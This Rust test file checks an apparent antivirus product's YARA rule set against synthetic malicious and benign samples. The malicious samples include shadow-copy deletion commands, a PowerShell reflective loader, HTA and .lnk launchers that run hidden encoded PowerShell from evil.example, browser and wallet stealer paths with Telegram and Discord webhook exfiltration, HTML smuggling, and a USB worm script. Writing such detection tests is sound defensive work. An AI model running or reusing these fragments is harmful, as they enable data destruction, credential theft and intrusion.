// SPDX-License-Identifier: MPL-2.0

//! FC-12: quality gate for the curated `rules/core/*.yar` signature-factory rule set.
//!
//! Verifies that the shipped rule files:
//! - compile strictly **together with** the engine's built-in rules (no identifier
//!   collisions — the updater compiles both into one compiler, so a collision would
//!   silently drop the entire bundle `rules.yar`);
//! - never detect their own source text, alone or merged exactly as
//!   `s8guard-cli sig pack` persists it (no self-false-positive on `rules.yar`);
//! - hit synthetic positive samples assembled at runtime and stay silent on benign
//!   look-alikes (administrative scripts, security articles, signed-style PEs);
//! - contain no plaintext EICAR string (Red Line 5).

use std::fs;
use std::path::{Path, PathBuf};

use s8guard_core::{builtin_yara_sources, YaraEngine, YaraRuleSource, BUILTIN_YARA_FILE_COUNT};

fn repo_root() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("..").join("..")
}

fn load_core_rule_files() -> Vec<(String, String)> {
    let dir = repo_root().join("rules").join("core");
    let mut files: Vec<(String, String)> = fs::read_dir(&dir)
        .expect("rules/core directory must exist")
        .map(|entry| entry.expect("dir entry").path())
        .filter(|p| {
            p.extension()
                .and_then(|e| e.to_str())
                .is_some_and(|e| e.eq_ignore_ascii_case("yar"))
        })
        .map(|p| {
            let name = format!(
                "rules/core/{}",
                p.file_name().expect("file name").to_string_lossy()
            );
            let text = fs::read_to_string(&p).expect("rule file must be UTF-8");
            (name, text)
        })
        .collect();
    files.sort();
    assert!(
        files.len() >= 4,
        "expected the curated core rule files, found {}",
        files.len()
    );
    files
}

/// Mirrors `s8guard-updater`'s `sig pack` merge format for the persisted `rules.yar`.
fn merged_like_sig_pack(files: &[(String, String)]) -> String {
    let mut merged = String::new();
    for (origin, src) in files {
        merged.push_str("// --- source: ");
        merged.push_str(origin);
        merged.push_str(" ---\n");
        merged.push_str(src);
        if !src.ends_with('\n') {
            merged.push('\n');
        }
        merged.push('\n');
    }
    merged
}

fn engine_builtin_plus_core(files: &[(String, String)]) -> YaraEngine {
    let decoded_builtins = builtin_yara_sources();
    let mut sources: Vec<YaraRuleSource<'_>> = decoded_builtins
        .iter()
        .map(|(origin, src)| YaraRuleSource::new(origin, src.as_str()))
        .collect();
    for (origin, src) in files {
        sources.push(YaraRuleSource::new(origin.as_str(), src.as_str()));
    }
    YaraEngine::from_sources_strict(&sources)
        .expect("rules/core must compile strictly together with the built-in rules")
}

fn core_only_engine(files: &[(String, String)]) -> YaraEngine {
    let merged = merged_like_sig_pack(files);
    YaraEngine::from_source("rules.yar", &merged)
        .expect("merged rules.yar (sig pack format) must compile as one source")
}

fn matched_rules(engine: &YaraEngine, data: &[u8]) -> Vec<String> {
    engine
        .scan_bytes(data)
        .expect("scan")
        .matches
        .into_iter()
        .map(|m| m.rule_name)
        .collect()
}

fn utf16le(text: &str) -> Vec<u8> {
    text.encode_utf16().flat_map(u16::to_le_bytes).collect()
}

/// Red Line 5: the EICAR pattern exists only in memory at test runtime (XOR-decoded).
fn eicar_bytes() -> Vec<u8> {
    const KEY: u8 = 0x5A;
    const PART_A: [u8; 27] = [
        0x02, 0x6F, 0x15, 0x7B, 0x0A, 0x7F, 0x1A, 0x1B, 0x0A, 0x01, 0x6E, 0x06, 0x0A, 0x00, 0x02,
        0x6F, 0x6E, 0x72, 0x0A, 0x04, 0x73, 0x6D, 0x19, 0x19, 0x73, 0x6D, 0x27,
    ];
    const PART_B: [u8; 41] = [
        0x7E, 0x1F, 0x13, 0x19, 0x1B, 0x08, 0x77, 0x09, 0x0E, 0x1B, 0x14, 0x1E, 0x1B, 0x08, 0x1E,
        0x77, 0x1B, 0x14, 0x0E, 0x13, 0x0C, 0x13, 0x08, 0x0F, 0x09, 0x77, 0x0E, 0x1F, 0x09, 0x0E,
        0x77, 0x1C, 0x13, 0x16, 0x1F, 0x7B, 0x7E, 0x12, 0x71, 0x12, 0x70,
    ];
    PART_A
        .iter()
        .chain(PART_B.iter())
        .map(|b| b ^ KEY)
        .collect()
}

const IMAGE_SCN_CNT_INITIALIZED_DATA: u32 = 0x0000_0040;
const IMAGE_SCN_MEM_READ: u32 = 0x4000_0000;

/// Builds a harmless, parseable, *unsigned* PE32+ image with one `.rdata` section.
fn build_unsigned_pe64(rdata: &[u8]) -> Vec<u8> {
    const FILE_ALIGNMENT: usize = 0x200;
    const SECTION_ALIGNMENT: usize = 0x1000;
    const PE_OFFSET: usize = 0x80;
    const OPT_HEADER_SIZE: usize = 0xF0;

    let size_of_headers = FILE_ALIGNMENT;
    let raw_size = rdata.len().div_ceil(FILE_ALIGNMENT) * FILE_ALIGNMENT;
    let virt_size = rdata.len().div_ceil(SECTION_ALIGNMENT) * SECTION_ALIGNMENT;
    let mut buf = vec![0u8; size_of_headers + raw_size];

    buf[0] = b'M';
    buf[1] = b'Z';
    buf[0x3C..0x40].copy_from_slice(&(PE_OFFSET as u32).to_le_bytes());
    buf[PE_OFFSET..PE_OFFSET + 4].copy_from_slice(b"PE\0\0");

    let coff = PE_OFFSET + 4;
    buf[coff..coff + 2].copy_from_slice(&0x8664u16.to_le_bytes());
    buf[coff + 2..coff + 4].copy_from_slice(&1u16.to_le_bytes());
    buf[coff + 16..coff + 18].copy_from_slice(&(OPT_HEADER_SIZE as u16).to_le_bytes());
    buf[coff + 18..coff + 20].copy_from_slice(&0x0022u16.to_le_bytes());

    let opt = coff + 20;
    buf[opt..opt + 2].copy_from_slice(&0x020Bu16.to_le_bytes());
    buf[opt + 16..opt + 20].copy_from_slice(&(SECTION_ALIGNMENT as u32).to_le_bytes());
    buf[opt + 24..opt + 32].copy_from_slice(&0x0000_0001_4000_0000u64.to_le_bytes());
    buf[opt + 32..opt + 36].copy_from_slice(&(SECTION_ALIGNMENT as u32).to_le_bytes());
    buf[opt + 36..opt + 40].copy_from_slice(&(FILE_ALIGNMENT as u32).to_le_bytes());
    buf[opt + 48..opt + 50].copy_from_slice(&6u16.to_le_bytes());
    buf[opt + 56..opt + 60]
        .copy_from_slice(&((SECTION_ALIGNMENT + virt_size) as u32).to_le_bytes());
    buf[opt + 60..opt + 64].copy_from_slice(&(size_of_headers as u32).to_le_bytes());
    buf[opt + 68..opt + 70].copy_from_slice(&3u16.to_le_bytes());
    buf[opt + 108..opt + 112].copy_from_slice(&16u32.to_le_bytes());

    let sec = opt + OPT_HEADER_SIZE;
    buf[sec..sec + 6].copy_from_slice(b".rdata");
    buf[sec + 8..sec + 12].copy_from_slice(&(rdata.len() as u32).to_le_bytes());
    buf[sec + 12..sec + 16].copy_from_slice(&(SECTION_ALIGNMENT as u32).to_le_bytes());
    buf[sec + 16..sec + 20].copy_from_slice(&(raw_size as u32).to_le_bytes());
    buf[sec + 20..sec + 24].copy_from_slice(&(size_of_headers as u32).to_le_bytes());
    buf[sec + 36..sec + 40]
        .copy_from_slice(&(IMAGE_SCN_CNT_INITIALIZED_DATA | IMAGE_SCN_MEM_READ).to_le_bytes());

    buf[size_of_headers..size_of_headers + rdata.len()].copy_from_slice(rdata);
    buf
}

#[test]
fn core_rules_compile_with_builtins_and_merged_like_sig_pack() {
    let files = load_core_rule_files();
    let combined = engine_builtin_plus_core(&files);
    assert!(combined.rule_count() > BUILTIN_YARA_FILE_COUNT);

    let core_only = core_only_engine(&files);
    assert!(
        core_only.rule_count() >= 8,
        "expected >= 8 curated core rules"
    );

    for (origin, src) in &files {
        YaraEngine::from_source(origin, src)
            .unwrap_or_else(|err| panic!("{origin} must compile standalone: {err}"));
        for line in src.lines() {
            let trimmed = line.trim_start();
            if let Some(rest) = trimmed.strip_prefix("rule ") {
                assert!(
                    rest.starts_with("S8C_"),
                    "{origin}: core rule identifiers must use the S8C_ prefix: {trimmed}"
                );
            }
        }
    }
}

#[test]
fn core_rules_never_detect_their_own_source_or_the_persisted_rules_yar() {
    let files = load_core_rule_files();
    let combined = engine_builtin_plus_core(&files);
    let merged = merged_like_sig_pack(&files);

    let hits = matched_rules(&combined, merged.as_bytes());
    assert!(
        hits.is_empty(),
        "persisted rules.yar self-detected: {hits:?}"
    );

    for (origin, src) in &files {
        let hits = matched_rules(&combined, src.as_bytes());
        assert!(hits.is_empty(), "{origin} self-detected: {hits:?}");
    }

    let allowlist =
        fs::read(repo_root().join("rules").join("allowlist_hashes.txt")).expect("allowlist file");
    assert!(matched_rules(&combined, &allowlist).is_empty());
}

#[test]
fn core_rule_files_contain_no_plaintext_eicar_string() {
    let eicar = eicar_bytes();
    assert_eq!(eicar.len(), 68);
    let needle_head = &eicar[..27];
    for (origin, src) in load_core_rule_files() {
        assert!(
            !src.as_bytes()
                .windows(needle_head.len())
                .any(|w| w == needle_head),
            "{origin} contains a plaintext EICAR fragment (Red Line 5)"
        );
    }
}

#[test]
fn core_rules_detect_synthetic_positive_samples() {
    let files = load_core_rule_files();
    let engine = core_only_engine(&files);

    // EICAR (assembled in memory only).
    assert!(matched_rules(&engine, &eicar_bytes()).contains(&"S8C_EICAR_Test_File".to_string()));

    // Double-extortion ransom note (UTF-16LE, as many families drop them).
    let onion_label = "abcdefghijklmnopqrstuvwxyz234567".repeat(2);
    let onion = format!("{}.onion", &onion_label[..56]);
    let note = format!(
        "!!! ATTENTION !!!\r\nAll of your servers have been encrypted.\r\n\
         Your documents have been exfiltrated and will be published on our leak site.\r\n\
         Contact us only via Tor Browser: http://{onion}/chat\r\n"
    );
    assert!(matched_rules(&engine, &utf16le(&note))
        .contains(&"S8C_Ransom_Note_Double_Extortion".to_string()));

    // Recovery inhibition batch sequence.
    let batch = "@echo off\r\nvssadmin.exe Delete Shadows /All /Quiet\r\n\
                 bcdedit /set {default} recoveryenabled No\r\n\
                 wbadmin delete catalog -quiet\r\n";
    assert!(matched_rules(&engine, batch.as_bytes())
        .contains(&"S8C_Ransom_Recovery_Inhibition_Commands".to_string()));

    // Obfuscated VBS dropper.
    let mut vbs = String::from(
        "Set x = CreateObject(\"MSXML2.XMLHTTP\")\nSet s = CreateObject(\"ADODB.Stream\")\n\
         s.SaveToFile p, 2\nSet w = CreateObject(\"WScript.Shell\")\nw.Run p\nu = ",
    );
    for code in 60..85 {
        vbs.push_str(&format!("Chr({code}) & "));
    }
    vbs.push_str("\"\"\n");
    assert!(matched_rules(&engine, vbs.as_bytes())
        .contains(&"S8C_Script_VBS_JS_Obfuscated_Dropper".to_string()));

    // PowerShell reflective loader.
    let ps = "$b=[Convert]::FromBase64String($d)\n$a=[System.Reflection.Assembly]::Load($b)\n\
              $a.EntryPoint.Invoke($null, $null)\n";
    assert!(matched_rules(&engine, ps.as_bytes())
        .contains(&"S8C_PowerShell_Reflective_Assembly_Loader".to_string()));

    // HTA launcher with encoded hidden PowerShell.
    let hta = format!(
        "<html><head><HTA:APPLICATION ID=\"x\"></head><script language=\"VBScript\">\n\
         CreateObject(\"WScript.Shell\").Run \"powershell -w hidden -enc {}\", 0\n</script></html>",
        "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABTAHkAcwB0AGUAbQA="
    );
    assert!(matched_rules(&engine, hta.as_bytes())
        .contains(&"S8C_HTA_Encoded_PowerShell_Launcher".to_string()));

    // Stealer: browser + wallet + Telegram bot exfiltration (Python-style script).
    let stealer = "p1 = r'\\Google\\Chrome\\User Data\\Default\\Login Data'\n\
                   p2 = r'\\Mozilla\\Firefox\\Profiles' + '/logins.json'\n\
                   w = r'\\Exodus\\exodus.wallet'\n\
                   url = 'https://api.telegram.org/bot' + token + '/sendDocument'\n";
    assert!(matched_rules(&engine, stealer.as_bytes())
        .contains(&"S8C_Stealer_Browser_Wallet_Chat_Exfil".to_string()));

    // Unsigned PE with the full process-hollowing chain.
    let apis = b"CreateProcessW\0NtUnmapViewOfSection\0WriteProcessMemory\0SetThreadContext\0ResumeThread\0";
    let pe = build_unsigned_pe64(apis);
    assert!(
        matched_rules(&engine, &pe).contains(&"S8C_Loader_Unsigned_Process_Hollowing".to_string())
    );
}

#[test]
fn core_rules_stay_silent_on_benign_look_alikes() {
    let files = load_core_rule_files();
    let engine = engine_builtin_plus_core(&files);

    let benign: Vec<(&str, Vec<u8>)> = vec![
        (
            "admin backup script (shadow copy listing only)",
            b"vssadmin list shadows\r\nwbadmin get versions\r\nbcdedit /enum\r\n".to_vec(),
        ),
        (
            "security news article about ransomware (no extortion channel)",
            b"Researchers explained how victims' files are encrypted and how backups help. \
              The gang threatened that data will be published, according to the report."
                .to_vec(),
        ),
        (
            "VBS downloader without obfuscation (legit logon script)",
            b"Set x = CreateObject(\"MSXML2.XMLHTTP\")\nSet s = CreateObject(\"ADODB.Stream\")\n\
              s.SaveToFile \"C:\\\\Temp\\\\policy.xml\", 2\nSet w = CreateObject(\"WScript.Shell\")\n"
                .to_vec(),
        ),
        (
            "PowerShell module loading an embedded assembly without invoking an entry point",
            b"$bytes = [Convert]::FromBase64String($dll)\n[System.Reflection.Assembly]::Load($bytes) | Out-Null\n\
              Import-Module MyCompany.Tools\n"
                .to_vec(),
        ),
        (
            "password-manager style browser import (no wallet, no chat exfil)",
            b"\\Google\\Chrome\\User Data\\Default\\Login Data\n\\Mozilla\\Firefox\\Profiles\nlogins.json\nkey4.db\n"
                .to_vec(),
        ),
        (
            "unsigned PE with only debugger-style APIs (no section unmapping)",
            build_unsigned_pe64(b"CreateProcessW\0WriteProcessMemory\0SetThreadContext\0ResumeThread\0"),
        ),
        (
            "Cygwin/MSYS POSIX fork runtime DLL (v1.11.1 regression)",
            build_unsigned_pe64(
                b"cygwin1.dll\0cygwin_internal\0CreateProcessW\0NtUnmapViewOfSection\0WriteProcessMemory\0SetThreadContext\0ResumeThread\0",
            ),
        ),
        (
            "Adobe Acrobat WebResources JS bundle with Blob download helper (v1.11.1 regression)",
            b"/* Adobe Acrobat dc-core.js */\n!function(){var tag='<script>';var raw=atob(x);var b=new Blob([raw]);var u=URL.createObjectURL(b);a.download='export.zip';}();".to_vec(),
        ),
        (
            "benign dev .lnk launching cmd.exe with documentation URL (v1.11.1 regression)",
            [
                &[0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00][..],
                b"C:\\Windows\\System32\\cmd.exe /k echo Docs: https://example.org/help",
            ]
            .concat(),
        ),
        (
            "legitimate USB software disc autorun.inf launching Setup.exe",
            b"[autorun]\r\nopen=Setup.exe\r\nicon=Setup.exe,0\r\nlabel=MyDriverDisc\r\n".to_vec(),
        ),
        (
            "legitimate Windows .lnk shortcut to notepad.exe",
            [
                &[0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00][..],
                b"C:\\Windows\\System32\\notepad.exe\0readme.txt",
            ]
            .concat(),
        ),
        (
            "legitimate OneNote notebook with meeting notes (no embedded script)",
            [
                &[
                    0xE4, 0x52, 0x5C, 0x7B, 0x8C, 0xD8, 0xA7, 0x4D, 0xAE, 0xB1, 0x53, 0x78, 0xD0,
                    0x29, 0x96, 0xD3,
                ][..],
                b"Quarterly planning notes and architecture review checklist.",
            ]
            .concat(),
        ),
        (
            "benign DPAPI credential backup utility (no crypto wallet, no C2 webhook)",
            b"CryptUnprotectData\0Local State\0Login Data\0export_encrypted_vault.json".to_vec(),
        ),
        (
            "benign HTML page with normal download link",
            b"<html><body><a href=\"report.pdf\" download>Download PDF</a></body></html>".to_vec(),
        ),
        (
            "benign RTF letter without embedded exploit objects",
            b"{\\rtf1\\ansi Hello team, attached are the meeting minutes for Q4. }".to_vec(),
        ),
        ("0-byte empty file", Vec::new()),
    ];

    for (label, data) in benign {
        let hits = matched_rules(&engine, &data);
        assert!(hits.is_empty(), "false positive on {label}: {hits:?}");
    }
}

#[test]
fn core_usb_rules_detect_malicious_autorun_and_shortcut_worm() {
    let files = load_core_rule_files();
    let engine = engine_builtin_plus_core(&files);

    let autorun = b"[autorun]\r\nshellexecute=wscript.exe RECYCLER\\drive.vbs\r\n";
    let hits = matched_rules(&engine, autorun);
    assert!(
        hits.iter()
            .any(|r| r == "S8C_USB_Autorun_Suspicious_Launch"),
        "expected S8C_USB_Autorun_Suspicious_Launch hit, got {hits:?}"
    );

    let worm_script = b"For Each d In fso.Drives\r\nIf d.DriveType = 1 Then\r\n  shell.Run \"attrib +h +s \" & f\r\n  Set lnk = shell.CreateShortcut(p)\r\nEnd If\r\nNext\r\n";
    let hits = matched_rules(&engine, worm_script);
    assert!(
        hits.iter().any(|r| r == "S8C_USB_Shortcut_Worm_Script"),
        "expected S8C_USB_Shortcut_Worm_Script hit, got {hits:?}"
    );
}

#[test]
fn core_phishing_and_infostealer_rules_detect_positive_samples() {
    let files = load_core_rule_files();
    let engine = engine_builtin_plus_core(&files);

    // 1. Malicious .lnk phishing launcher
    let mut lnk = vec![0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00];
    lnk.extend_from_slice(&utf16le(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -w hidden -enc SQBFAFgA https://evil.example/a.ps1",
    ));
    let hits = matched_rules(&engine, &lnk);
    assert!(
        hits.iter().any(|r| r == "S8C_Phishing_LNK_Script_Launcher"),
        "expected S8C_Phishing_LNK_Script_Launcher hit, got {hits:?}"
    );

    // 2. Malicious OneNote embedded script lure
    let mut one = vec![
        0xE4, 0x52, 0x5C, 0x7B, 0x8C, 0xD8, 0xA7, 0x4D, 0xAE, 0xB1, 0x53, 0x78, 0xD0, 0x29, 0x96,
        0xD3,
    ];
    one.extend_from_slice(b"invoice.hta\0CreateObject(\"WScript.Shell\").Run \"powershell -nop\"");
    let hits = matched_rules(&engine, &one);
    assert!(
        hits.iter()
            .any(|r| r == "S8C_Phishing_OneNote_Embedded_Script"),
        "expected S8C_Phishing_OneNote_Embedded_Script hit, got {hits:?}"
    );

    // 3. Infostealer combining DPAPI + browser + MetaMask extension ID + Discord webhook C2
    let stealer = b"CryptUnprotectData\0Local State\0nkbihfbeogaeaoehlefnkodbefgpgknn\0https://discord.com/api/webhooks/123456/token";
    let hits = matched_rules(&engine, stealer);
    assert!(
        hits.iter()
            .any(|r| r == "S8C_Infostealer_Credential_Wallet_C2"),
        "expected S8C_Infostealer_Credential_Wallet_C2 hit, got {hits:?}"
    );

    // 4. HTML Smuggling reconstructing an .iso blob client-side
    let html_smug = b"<html><script>var d=atob('AAAA');var b=new Blob([d]);var a=document.createElement('a');a.href=URL.createObjectURL(b);a.download='invoice.iso';a.click();</script></html>";
    let hits = matched_rules(&engine, html_smug);
    assert!(
        hits.iter()
            .any(|r| r == "S8C_Phishing_HTML_Smuggling_Blob_ISO"),
        "expected S8C_Phishing_HTML_Smuggling_Blob_ISO hit, got {hits:?}"
    );

    // 5. Weaponized RTF Equation.3 exploit document
    let rtf_exp = b"{\\rtf1\\ansi{\\object\\objemb{\\*\\objclass Equation.3}{\\*\\objdata 010500000200000002ce020000000000c000000000000046}}}";
    let hits = matched_rules(&engine, rtf_exp);
    assert!(
        hits.iter()
            .any(|r| r == "S8C_Office_RTF_Equation_Exploit_Lure"),
        "expected S8C_Office_RTF_Equation_Exploit_Lure hit, got {hits:?}"
    );
}
